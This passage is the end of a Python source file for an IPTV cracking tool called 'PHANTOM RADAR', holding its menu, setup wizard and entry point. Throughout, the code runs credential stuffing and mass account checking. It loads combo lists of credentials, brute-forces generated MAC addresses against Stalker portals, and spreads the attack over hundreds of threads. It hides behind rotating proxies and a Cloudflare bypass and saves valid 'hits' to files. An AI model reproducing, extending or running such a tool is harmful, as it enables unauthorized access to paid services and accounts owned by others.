    _nf_log(f"📡 PHANTOM RADAR {VERSION_DISPLAY} · Bay: Entertainmet — READY")
    _nf_log(f"Scanner: {SCANNER_USER}")
    _nf_log(f"Engine: {STATE.get('scan_engine', 'curl_cffi')}")
    _nf_log(f"Proxies: {len(_PROXY_LIST)}")
    _nf_log(f"MAC OUIs selected: {len(MAC_OUI_SELECTED)}")
    _nf_log("Hotkeys: S=fire  X=abort  P=standby  C=resume  Q=exit")

    # Register all translatable widgets so language switching works
    try:
        _n_i18n = _i18n_register_widget_tree(root)
        _nf_log(f"i18n: {_n_i18n} translatable widgets registered")
    except Exception as _e:
        _nf_log(f"i18n register err: {_e}")

    root.after(200, _tick)
    try:
        root.mainloop()
    except KeyboardInterrupt:
        pass
    finally:
        try:
            STOP_FLAG.set()
        except Exception:
            pass
        try:
            EXIT_FLAG.set()
        except Exception:
            pass
        try:
            MAC_GEN_STOP.set()
        except Exception:
            pass
        try:
            RADAR_BEEP.stop()
        except Exception:
            pass


def dashboard_loop():
    try:
        interval = _refresh_interval()
    except Exception:
        interval = 0.25
    while not EXIT_FLAG.is_set():
        try:
            if _IN_DIALOG.is_set():
                _time.sleep(0.15)
                continue
            _time.sleep(interval)
        except Exception:
            try:
                _time.sleep(0.25)
            except Exception:
                pass


def main():
    global SCANNER_USER
    safe_print(f"{GOLD}📡 PHANTOM RADAR {VERSION_DISPLAY}{RST}")
    safe_print(f"{ICE}Bay: Entertainmet{RST}")
    nm = safe_input("Your name/tag [ENTER = 𝐌𝐎𝐈𝐒𝐄𝐒 𝐈𝐒𝐀𝐈𝐀𝐇]: ").strip()
    SCANNER_USER = nm[:40] if nm else DEFAULT_SCANNER_NAME
    safe_print(f"{GRN}[+] Scanner: {SCANNER_USER}{RST}")

    s = SYM
    try:
        _threading.Thread(
            target=_order_rotator,
            daemon=True,
            name="orders").start()
    except Exception:
        pass
    try:
        _threading.Thread(
            target=_proxy_auto_refresh_loop,
            daemon=True,
            name="proxy-auto").start()
    except Exception:
        pass

    def _bg_snd():
        try:
            init_sound_system()
        except Exception:
            pass
    _threading.Thread(target=_bg_snd, daemon=True, name="cli-sound").start()

    clear_screen()
    safe_print(f"{GRN}[+] Terminal mode ready. Loading menu...{RST}\n")

    scan_mode = None
    while scan_mode is None:
        clear_screen()
        safe_print(f"\n{ICE}{s['tl']}{s['h'] * 58}{s['tr']}{RST}")
        safe_print(
            f"{ICE}{ s['v']}{RST} {GOLD}{ s['bullet']} SCAN MODE{RST}{ ' ' * 42}{ICE}{ s['v']}{RST}")
        safe_print(f"{ICE}{s['lt']}{s['d_h'] * 58}{s['rt']}{RST}")
        safe_print(
            f"{ICE}{ s['v']}{RST} {GOLD}[1]{RST} {ICE}M3U / XTREAM CODES SCAN{RST}{ ' ' * 28}{ICE}{ s['v']}{RST}")
        safe_print(
            f"{ICE}{ s['v']}{RST} {GOLD}[2]{RST} {MAG}MAC / STALKER PORTAL SCAN{RST}{ ' ' * 28}{ICE}{ s['v']}{RST}")
        safe_print(
            f"{ICE}{ s['v']}{RST} {GOLD}[3]{RST} {CYAN}BOTH (M3U then MAC){RST}{ ' ' * 36}{ICE}{ s['v']}{RST}")
        safe_print(f"{ICE}{s['lt']}{s['d_h'] * 58}{s['rt']}{RST}")
        safe_print(
            f"{ICE}{ s['v']}{RST} {ORG}[4]{RST} {GOLD}M3U CHECKER + DNS INTEL{RST}{ ' ' * 27}{ICE}{ s['v']}{RST}")
        safe_print(
            f"{ICE}{ s['v']}{RST} {ORG}[5]{RST} {GOLD}AUTO PORT SCANNER{RST}{ ' ' * 35}{ICE}{ s['v']}{RST}")
        safe_print(
            f"{ICE}{ s['v']}{RST} {ORG}[6]{RST} {GOLD}SETTINGS / UPDATES / MAC HITS{RST}{ ' ' * 24}{ICE}{ s['v']}{RST}")
        safe_print(f"{ICE}{s['bl']}{s['h'] * 58}{s['br']}{RST}")
        mode_pick = (
            safe_input(
                f"{BLU}{ s['bullet']} Choice [1]: {RST}").strip() or '1')
        if mode_pick == '4':
            try:
                _do_m3u_checker()
            except Exception as _e:
                safe_print(f"{RED}[!] M3U checker error: {_e}{RST}")
            continue
        if mode_pick == '5':
            try:
                _port_scan_menu()
            except Exception as _e:
                safe_print(f"{RED}[!] Port scan error: {_e}{RST}")
            continue
        if mode_pick == '6':
            try:
                _do_settings_menu()
            except Exception as _e:
                safe_print(f"{RED}[!] Settings error: {_e}{RST}")
            continue
        scan_mode = {'1': 'm3u', '2': 'mac', '3': 'both'}.get(mode_pick, 'm3u')
    with STATE_LOCK:
        STATE['scan_mode'] = scan_mode
    safe_print(f"{GRN}[+] Mode: {scan_mode.upper()}{RST}")

    if scan_mode in ('m3u', 'both'):
        clear_screen()
        safe_print(f"\n{ICE}{s['tl']}{s['h'] * 64}{s['tr']}{RST}")
        safe_print(
            f"{ICE}{ s['v']}{RST} {GOLD}TARGET PORTAL & DNS RECON{RST}{ ' ' * 38}{ICE}{ s['v']}{RST}")
        safe_print(f"{ICE}{s['bl']}{s['h'] * 64}{s['br']}{RST}")
        portal_in = safe_input(
            f"{BLU}{ s['bullet']} Target portal (e.g. iptv.example.com): {RST}").strip()
        if not portal_in:
            safe_print(f"{RED}No portal. Skipping M3U scan.{RST}")
        else:
            portal_full = portal_in.replace(
                'http://',
                '').replace(
                'https://',
                '').split('/')[0]
            _p_port = None
            _p_host = portal_full
            if ':' in portal_full:
                try:
                    _h, _, _p = portal_full.rpartition(':')
                    _p_port = int(_p)
                    _p_host = _h
                except Exception:
                    _p_port = None
                    _p_host = portal_full
            portal = portal_full
            with STATE_LOCK:
                STATE['portal'] = portal
                STATE['check_url'] = _p_host
            safe_print(f"\n{BLU}[*] Deep recon on {portal}...{RST}")
            dns = _dns_with_port(_p_host, _p_port)
            show_dns(dns)
            with STATE_LOCK:
                STATE['server_ip'] = dns.get('ip', '-')
                STATE['server_country'] = dns.get('country', '-')
                STATE['server_cc'] = dns.get('country_code', '')
                STATE['cloudflare'] = bool(dns.get('cloudflare'))
                STATE['server_city'] = dns.get('city', '-')
                STATE['server_tz'] = dns.get('timezone', '-')
                STATE['server_isp'] = dns.get('isp', '-')

            try:
                det = detect_target_type(_p_host, _p_port)
                safe_print(f"{ICE}Target type: {GOLD}{det['type']}{RST}")
                if det.get('mac_detail'):
                    safe_print(f"  MAC: {det['mac_detail']}")
                if det.get('xtream_detail'):
                    safe_print(f"  XTR: {det['xtream_detail']}")
            except Exception:
                pass

            safe_print(f"\n{ICE}─── CLOUDSCRAPER ───{RST}")
            if dns.get('cloudflare') and _HAS_CLOUDSCRAPER:
                if ask_yes(
                        "Cloudflare detected. Enable CloudScraper?", default=True):
                    if _init_cloudscraper():
                        with STATE_LOCK:
                            STATE['cs_enabled'] = True
                        safe_print(f"{GRN}[+] CloudScraper READY{RST}")

            if ask_yes("Configure proxies for this scan?", default=False):
                if _do_update_proxies(silent=False, validate=True):
                    safe_print(
                        f"{GRN}[+] {len(_PROXY_LIST)} proxies loaded{RST}")

            safe_print(f"\n{ICE}─── COMBO LOADING ───{RST}")
            combo_paths = _choose_combo_source()
            if not combo_paths:
                with STATE_LOCK:
                    combo_paths = [
                        p for p in (
                            STATE['combo_alpha'],
                            STATE['combo_bravo'],
                            STATE['combo_charlie']) if p]
            if not combo_paths:
                safe_print(f"{RED}No combo file selected. Skipping M3U.{RST}")
            else:
                combos, per_file = load_combos_fast(combo_paths,
                                                    workers=int(STATE.get("combo_load_workers", 32)))
                if not combos:
                    safe_print(f"{RED}[!] No valid combos found.{RST}")
                else:
                    for p, add, err in per_file:
                        if err:
                            safe_print(
                                f"{RED}    x { _C.path.basename(p)} - {err}{RST}")
                        else:
                            safe_print(
                                f"{GRN}    + {_C.path.basename(p)} -> {add}{RST}")
                    safe_print(f"{BLU}[+] MERGED: {len(combos)} combos{RST}")
                    with STATE_LOCK:
                        STATE['total'] = len(combos)
                        STATE['active_combo_files'] = [
                            _C.path.basename(p) for p in combo_paths]

                    threads = ask_int("Threads (1-512)", 24, 1, 512)
                    with STATE_LOCK:
                        STATE['threads'] = threads
                    delay = ask_int("Delay per request (ms, 0=off)", 0, 0)
                    with STATE_LOCK:
                        STATE['delay_ms'] = delay
                    hl = ask_int("Hit limit (0=unlimited)", 0, 0)
                    with STATE_LOCK:
                        STATE['hit_limit'] = hl
                    min_exp_days = ask_int(
                        "Ignore hits ending within (days, 0=off)", 0, 0)
                    with STATE_LOCK:
                        STATE['min_expiry_days'] = min_exp_days
                    nick_in = safe_input(
                        f"{BLU}{ s['bullet']} Optional nickname (ENTER to skip): {RST}").strip()
                    with STATE_LOCK:
                        STATE['nickname'] = nick_in[:32] if nick_in else ''
                    if ask_yes("Auto-save hits to file?", default=True):
                        with STATE_LOCK:
                            STATE['auto_save'] = True
                    if ask_yes("Enable sounds?", default=True):
                        SOUND.enabled = True
                    else:
                        SOUND.enabled = False

                    if ask_yes("COMPACT HITS (counts + flags only)?",
                               default=False):
                        with STATE_LOCK:
                            STATE['compact_hits'] = True
                    else:
                        with STATE_LOCK:
                            STATE['compact_hits'] = False

                    safe_portal = re.sub(r'[^A-Za-z0-9_.-]', '_', _p_host)
                    hit_file = _C.path.join(
                        hits_dir(), f'ALPHA_HITS_{safe_portal}.txt')
                    with STATE_LOCK:
                        STATE['hit_file'] = hit_file

                    safe_print(
                        f"\n{GOLD}[!] FIRING on {portal} — { len(combos)} combos, {threads} threads{RST}")
                    try:
                        safe_input(
                            f"{BLU}{ s['bullet']} Press ENTER to launch...{RST}")
                    except Exception:
                        pass

                    start_key_listener()
                    play_hit_sound()
                    try:
                        RADAR_BEEP.start()
                    except Exception:
                        pass
                    with STATE_LOCK:
                        STATE['start_time'] = _time.time()
                        STATE['running'] = True
                        STATE['status'] = 'ENGAGED'
                    try:
                        _threading.Thread(
                            target=dashboard_loop, daemon=True, name="dash").start()
                    except Exception:
                        pass

                    n = len(combos)
                    chunk_size = max(1, (n + threads - 1) // threads)
                    chunks = [combos[i:i + chunk_size]
                              for i in range(0, n, chunk_size)]
                    ths = []
                    for i, c in enumerate(chunks):
                        t = _threading.Thread(target=worker, args=(
                            c, i), daemon=True, name=f"worker-{i}")
                        t.start()
                        ths.append(t)
                    try:
                        for t in ths:
                            t.join(timeout=7200)
                    except KeyboardInterrupt:
                        STOP_FLAG.set()
                    STOP_FLAG.set()
                    try:
                        RADAR_BEEP.stop()
                    except Exception:
                        pass
                    with STATE_LOCK:
                        STATE['running'] = False
                        STATE['status'] = f"COMPLETE - {STATE['hits']} hits"

                    safe_print(f"\n{GRN}┌─── M3U MISSION COMPLETE ───┐{RST}")
                    safe_print(f"{GRN}  HITS    : {STATE['hits']}{RST}")
                    safe_print(
                        f"{GRN}  CHECKED : {STATE['checked']}/{STATE['total']}{RST}")
                    safe_print(f"{GRN}  HITS FILE: {hit_file}{RST}")
                    safe_print(f"{GRN}└────────────────────────────┘{RST}")
                    try:
                        safe_input(f"{GOLD}Press ENTER to continue...{RST}")
                    except Exception:
                        pass
                    try:
                        STOP_FLAG.clear()
                        _ABORT_REQUESTED.clear()
                    except Exception:
                        pass

    if scan_mode in ('mac', 'both'):
        clear_screen()
        safe_print(f"\n{ICE}{s['tl']}{s['h'] * 64}{s['tr']}{RST}")
        safe_print(
            f"{ICE}{ s['v']}{RST} {GOLD}MAC / STALKER PORTAL TARGET{RST}{ ' ' * 34}{ICE}{ s['v']}{RST}")
        safe_print(f"{ICE}{s['bl']}{s['h'] * 64}{s['br']}{RST}")
        mac_portal_in = safe_input(
            f"{BLU}{s['bullet']} Portal (e.g. mag.example.com:8080): {RST}").strip()
        if not mac_portal_in:
            safe_print(f"{RED}No portal. Skipping MAC scan.{RST}")
        else:
            mac_portal = mac_portal_in.replace(
                'http://',
                '').replace(
                'https://',
                '').split('/')[0]
            with STATE_LOCK:
                STATE['mac_portal'] = mac_portal
                STATE['mac_check_url'] = mac_portal
            safe_print(f"\n{BLU}[*] Recon on {mac_portal}...{RST}")
            try:
                mac_dns = dns_info(mac_portal.split(':')[0])
                show_dns(mac_dns)
            except Exception:
                mac_dns = {}

            safe_print(f"\n{ICE}─── MAC PATH SELECTION ───{RST}")
            safe_print(f"{ICE}[0]{RST} AUTO-TRY ALL PATHS (recommended)")
            for _i, (_p, _lbl, _v) in enumerate(MAC_PATH_CATALOG):
                _tag = '' if _v == 'default' else f"  [{_v}]"
                safe_print(f"{ICE}[{_i + 1}]{RST} {_p}{_tag}  — {_lbl}")
            _path_pick = (
                safe_input(
                    f"{BLU}{ s['bullet']} Choose path [0]: {RST}").strip() or '0')
            try:
                _pi = int(_path_pick)
            except Exception:
                _pi = 0
            if _pi == 0 or _pi > len(MAC_PATH_CATALOG):
                with STATE_LOCK:
                    STATE['mac_auto_path'] = True
                    STATE['mac_path'] = 'portal.php'
                safe_print(f"{GRN}[+] AUTO-TRY ALL PATHS enabled{RST}")
            else:
                _sel_path, _sel_lbl, _sel_var = MAC_PATH_CATALOG[_pi - 1]
                with STATE_LOCK:
                    STATE['mac_auto_path'] = False
                    STATE['mac_path'] = _sel_path
                safe_print(
                    f"{GRN}[+] Using path: {_sel_path} ({_sel_lbl}){RST}")

            if not _PROXY_LIST:
                if ask_yes("Configure proxies for MAC scan?", default=True):
                    _do_update_proxies(silent=False, validate=True)

            clear_screen()
            safe_print(f"\n{ICE}MAC SCAN MODE{RST}")
            safe_print(
                f"{ICE}[1]{RST} AUTO-GENERATE — infinite random MACs (no files)")
            safe_print(
                f"{ICE}[2]{RST} FILES ONLY   — use PHANTOM / VIPER / RAPTOR")
            safe_print(
                f"{ICE}[3]{RST} HYBRID       — start with files, then auto-generate")
            mac_mode_pick = (
                safe_input(
                    f"{BLU}{ s['bullet']} Choice [1]: {RST}").strip() or '1')
            mac_mode = {
                '1': 'auto',
                '2': 'files',
                '3': 'hybrid'}.get(
                mac_mode_pick,
                'auto')

            safe_print(f"\n{ICE}MAC GENERATION MODE{RST}")
            safe_print(f"{ICE}[1]{RST} 🎲 RANDOM   (spread across all OUIs)")
            safe_print(
                f"{ICE}[2]{RST} 🔢 CASCADE  (sequential 00,01,02,... per OUI)")
            _gen_pick = (
                safe_input(
                    f"{BLU}{ s['bullet']} Choice [1]: {RST}").strip() or '1')
            _gen_mode = 'cascade' if _gen_pick == '2' else 'random'
            with STATE_LOCK:
                STATE['mac_gen_mode'] = _gen_mode
            safe_print(f"{GRN}[+] MAC gen mode: {_gen_mode.upper()}{RST}")

            mac_file_paths = []
            if mac_mode in ('files', 'hybrid'):
                for slot in MAC_SLOT_KEYS:
                    safe_print(
                        f"{MAC_SLOT_COLORS[slot]}{SYM['bullet']} {MAC_SLOT_LABELS[slot]}{RST}")
                    _mac_load_slot(slot)
                with STATE_LOCK:
                    mac_file_paths = [p for p in (STATE['mac_file_phantom'],
                                                  STATE['mac_file_viper'],
                                                  STATE['mac_file_raptor']) if p]
                if mac_mode == 'files' and not mac_file_paths:
                    safe_print(
                        f"{GOLD}[i] No files loaded — falling back to AUTO-GENERATE.{RST}")
                    mac_mode = 'auto'

            mac_threads = ask_int("Threads (1-256)", 64, 1, 256)
            with STATE_LOCK:
                STATE['threads'] = mac_threads
            mac_delay = ask_int("Delay per request (ms)", 0, 0)
            with STATE_LOCK:
                STATE['delay_ms'] = mac_delay
            mac_hit_limit = ask_int("Hit limit (0=unlimited)", 0, 0)
            with STATE_LOCK:
                STATE['hit_limit'] = mac_hit_limit
            mac_min_exp = ask_int(
                "Ignore hits ending within (days, 0=off)", 0, 0)
            with STATE_LOCK:
                STATE['min_expiry_days'] = mac_min_exp
            mac_nick = safe_input(
                f"{BLU}{ s['bullet']} Optional nickname (ENTER to skip): {RST}").strip()
            with STATE_LOCK:
                STATE['nickname'] = mac_nick[:32] if mac_nick else ''
            if ask_yes("Auto-save hits?", default=True):
                with STATE_LOCK:
                    STATE['auto_save'] = True
            if ask_yes("Enable sounds?", default=True):
                SOUND.enabled = True
            else:
                SOUND.enabled = False
            if ask_yes("COMPACT HITS (counts + flags only)?", default=False):
                with STATE_LOCK:
                    STATE['compact_hits'] = True
            else:
                with STATE_LOCK:
                    STATE['compact_hits'] = False

            safe_portal = re.sub(
                r'[^A-Za-z0-9_.-]', '_', mac_portal.split(':')[0])
            mac_hit_file = _C.path.join(
                mac_hits_dir(), f'ALPHA_MAC_HITS_{safe_portal}.txt')
            with STATE_LOCK:
                STATE['mac_hit_file'] = mac_hit_file

            with _MAC_SEEN_LOCK:
                _MAC_SEEN.clear()
            try:
                with _MAC_RECENT_LOCK:
                    _MAC_RECENT.clear()
            except Exception:
                pass
            with STATE_LOCK:
                STATE['total'] = 0
                STATE['mac_total_live'] = 0
                STATE['checked'] = 0
                STATE['hits'] = 0
                STATE['errors'] = 0
                STATE['start_time'] = _time.time()
                STATE['running'] = True
                STATE['status'] = 'MAC-ENGAGED'
                STATE['active_combo_files'] = [
                    f'[MAC-{mac_mode.upper()}] {mac_portal}']
                STATE['mac_autogen'] = mac_mode in ('auto', 'hybrid')

            try:
                while True:
                    MAC_QUEUE.get_nowait()
            except _queue.Empty:
                pass
            except Exception:
                pass

            if mac_file_paths:
                safe_print(f"{BLU}[*] Seeding MAC files...{RST}")
                seeded = _mac_seed_from_files(mac_file_paths)
                with STATE_LOCK:
                    STATE['total'] += seeded
                safe_print(f"{GRN}[+] Seeded {seeded} MACs{RST}")

            if mac_mode in ('auto', 'hybrid'):
                _start_mac_generator()
                burst = _mac_force_seed(5000)
                with STATE_LOCK:
                    STATE['total'] += burst
                safe_print(
                    f"{GRN}[+] MAC generator running ({_gen_mode}){RST}")

            start_key_listener()
            play_hit_sound()
            try:
                RADAR_BEEP.start()
            except Exception:
                pass
            try:
                _threading.Thread(
                    target=dashboard_loop,
                    daemon=True,
                    name="mac-dash").start()
            except Exception:
                pass

            # PRE-FLIGHT: large sweeps test proxies first
            if mac_threads >= 50 and _PROXY_LIST:
                safe_print(f"{BLU}[*] MAC pre-flight: testing proxy health...{RST}")
                try:
                    _pf = _mac_preflight_test(mac_portal, n=5)
                    if _pf['tested'] > 0:
                        if _pf['ok'] == 0:
                            safe_print(f"{GOLD}[!] 0/{_pf['tested']} proxies OK — consider fetching fresh proxies{RST}")
                        elif _pf['ok'] < _pf['tested']:
                            safe_print(f"{GOLD}[i] {_pf['ok']}/{_pf['tested']} proxies OK (best {_pf['best_ms']}ms){RST}")
                        else:
                            safe_print(f"{GRN}[+] All {_pf['tested']} proxies OK (best {_pf['best_ms']}ms){RST}")
                except Exception:
                    pass
            MAC_SCAN_ACTIVE.set()
            _mac_spawn_workers(mac_threads)
            safe_print(
                f"{GRN}[+] MAC workers spawned: {len(MAC_WORKER_THREADS)}{RST}")

            try:
                while not STOP_FLAG.is_set() and not EXIT_FLAG.is_set():
                    _time.sleep(0.5)
                    if (not STATE.get('mac_autogen', True)
                            and MAC_QUEUE.empty()
                            and all(not t.is_alive() for t in MAC_WORKER_THREADS)):
                        break
            except KeyboardInterrupt:
                STOP_FLAG.set()

            STOP_FLAG.set()
            MAC_SCAN_ACTIVE.clear()
            _stop_mac_generator()
            _mac_kill_workers()
            try:
                RADAR_BEEP.stop()
            except Exception:
                pass
            _time.sleep(0.6)
            with STATE_LOCK:
                STATE['running'] = False
                STATE['status'] = f"MAC COMPLETE — {STATE['hits']} hits"

            safe_print(f"\n{GRN}┌─── MAC MISSION COMPLETE ───┐{RST}")
            safe_print(f"{GRN}  HITS    : {STATE['hits']}{RST}")
            safe_print(f"{GRN}  CHECKED : {STATE['checked']}{RST}")
            safe_print(f"{GRN}  GEN'd   : {_MAC_GEN_COUNTER[0]}{RST}")
            safe_print(f"{GRN}  HITS FILE: {STATE.get('mac_hit_file')}{RST}")
            safe_print(f"{GRN}└────────────────────────────┘{RST}")
            try:
                safe_input(f"{GOLD}Press ENTER to continue...{RST}")
            except Exception:
                pass

    if RESTART_FLAG.is_set():
        safe_print(f"{GOLD}[!] RESTART requested — reloading wizard...{RST}")
        RESTART_FLAG.clear()
        try:
            return main()
        except Exception:
            pass
    else:
        _RESTART_DEPTH[0] = 0
    try:
        safe_input(f"{GOLD}Press ENTER to exit...{RST}")
    except Exception:
        pass


# ═══════════════════════════════════════════════════════════════════
#  ENTRY POINT
# ═══════════════════════════════════════════════════════════════════
if __name__ == '__main__':
    try:
        signal.signal(signal.SIGPIPE, signal.SIG_DFL)
    except Exception:
        pass
    try:
        args = [a.lower() for a in sys.argv[1:]]
        force_cli = ('--cli' in args or '--terminal' in args)
        want_gui = ('--gui' in args) or ('-g' in args) or ('gui' in args)
        if _HAS_TK and not force_cli:
            want_gui = True
        if want_gui and _HAS_TK:
            launch_gui()
        else:
            if want_gui and not _HAS_TK:
                safe_print(
                    "[!] tkinter not available — falling back to CLI mode")
            main()
    except KeyboardInterrupt:
        safe_print(f"\n{GOLD}Interrupted.{RST}")
    except SystemExit:
        raise
    except Exception as e:
        try:
            _write_crash("FATAL", _traceback.format_exc())
        except Exception:
            pass
        try:
            safe_print(f"\n{RED}FATAL: {type(e).__name__}: {e}{RST}")
            _traceback.print_exc()
        except Exception:
            pass
        try:
            input("\nPress ENTER to close...")
        except Exception:
            pass
    finally:
        try:
            STOP_FLAG.set()
        except Exception:
            pass
        try:
            EXIT_FLAG.set()
        except Exception:
            pass
        try:
            MAC_GEN_STOP.set()
        except Exception:
            pass
        try:
            RADAR_BEEP.stop()
        except Exception:
            pass
        try:
            if _TERMIOS_SAVED[0] is not None and _termios is not None:
                fd, old = _TERMIOS_SAVED[0]
                _termios.tcsetattr(fd, _termios.TCSANOW, old)
        except Exception:
            pass
        try:
            sys.stdout.write('\x1b[?25h\x1b[0m')
            sys.stdout.flush()
        except Exception:
            pass
        try:
            if _CRASH_FH is not None:
                _CRASH_FH.flush()
        except Exception:
            pass
